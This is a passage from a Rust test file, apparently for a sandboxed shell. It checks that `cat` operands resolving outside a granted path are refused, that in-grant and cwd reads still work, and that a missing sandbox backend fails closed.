    // `cat` of the same operand never reaches the jail: the door refuses
    // it before the spawn, and a file under the grant is still read.
    let mut plumbing = cmd("/bin/cat", &[&folds_outside]);
    plumbing.sandbox = Some(spec());
    match shell.run(plumbing).await {
        Err(ShellError::Blocked { reason }) => {
            assert_eq!(reason, door_refusal(&folds_outside));
        }
        other => panic!("expected the door's refusal, got {other:?}"),
    }
    let mut read = cmd("/bin/cat", &[&format!("{root}/granted/sub/../inside.txt")]);
    read.sandbox = Some(spec());
    let read = shell.run(read).await.unwrap();
    assert_eq!(read.status, 0, "an operand that folds inside the grant");
    assert_eq!(read.stdout, "12345");
    let _ = std::fs::remove_dir_all(&root);
}

#[tokio::test]
async fn confined_cat_of_a_cwd_file_still_reaches_the_backend() {
    // The mutation: a relative in-cwd operand is not this door.
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let mut spec = SandboxSpec::new();
    spec.fs_read = vec!["./README.md".into()];
    let mut c = cmd("cat", &["README.md"]);
    c.sandbox = Some(spec);
    let r = shell.run(c).await.unwrap();
    assert_eq!(
        r.stdout.trim(),
        "CONFINED",
        "cat of a cwd file still reaches confine"
    );
}

#[tokio::test]
async fn a_spec_without_a_backend_fails_closed() {
    // A command asks to be confined (spec present) but NO backend is wired →
    // refuse rather than run it unconfined.
    let mut c = cmd("echo", &["hi"]);
    c.sandbox = Some(SandboxSpec::new());
    let err = shell().run(c).await.unwrap_err();
    assert!(
        matches!(err, ShellError::Blocked { .. }),
        "no backend → fail closed, got {err:?}"
    );
}

#[tokio::test]
async fn no_spec_runs_unconfined_even_with_a_backend() {
    // No SandboxSpec on the command → today's behavior, the backend is NOT
    // invoked (the marker would have fired).
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let r = shell.run(cmd("echo", &["hi"])).await.unwrap();
    assert_eq!(
        r.stdout.trim(),
        "hi",
        "unconfined: the backend was not applied"
    );
}
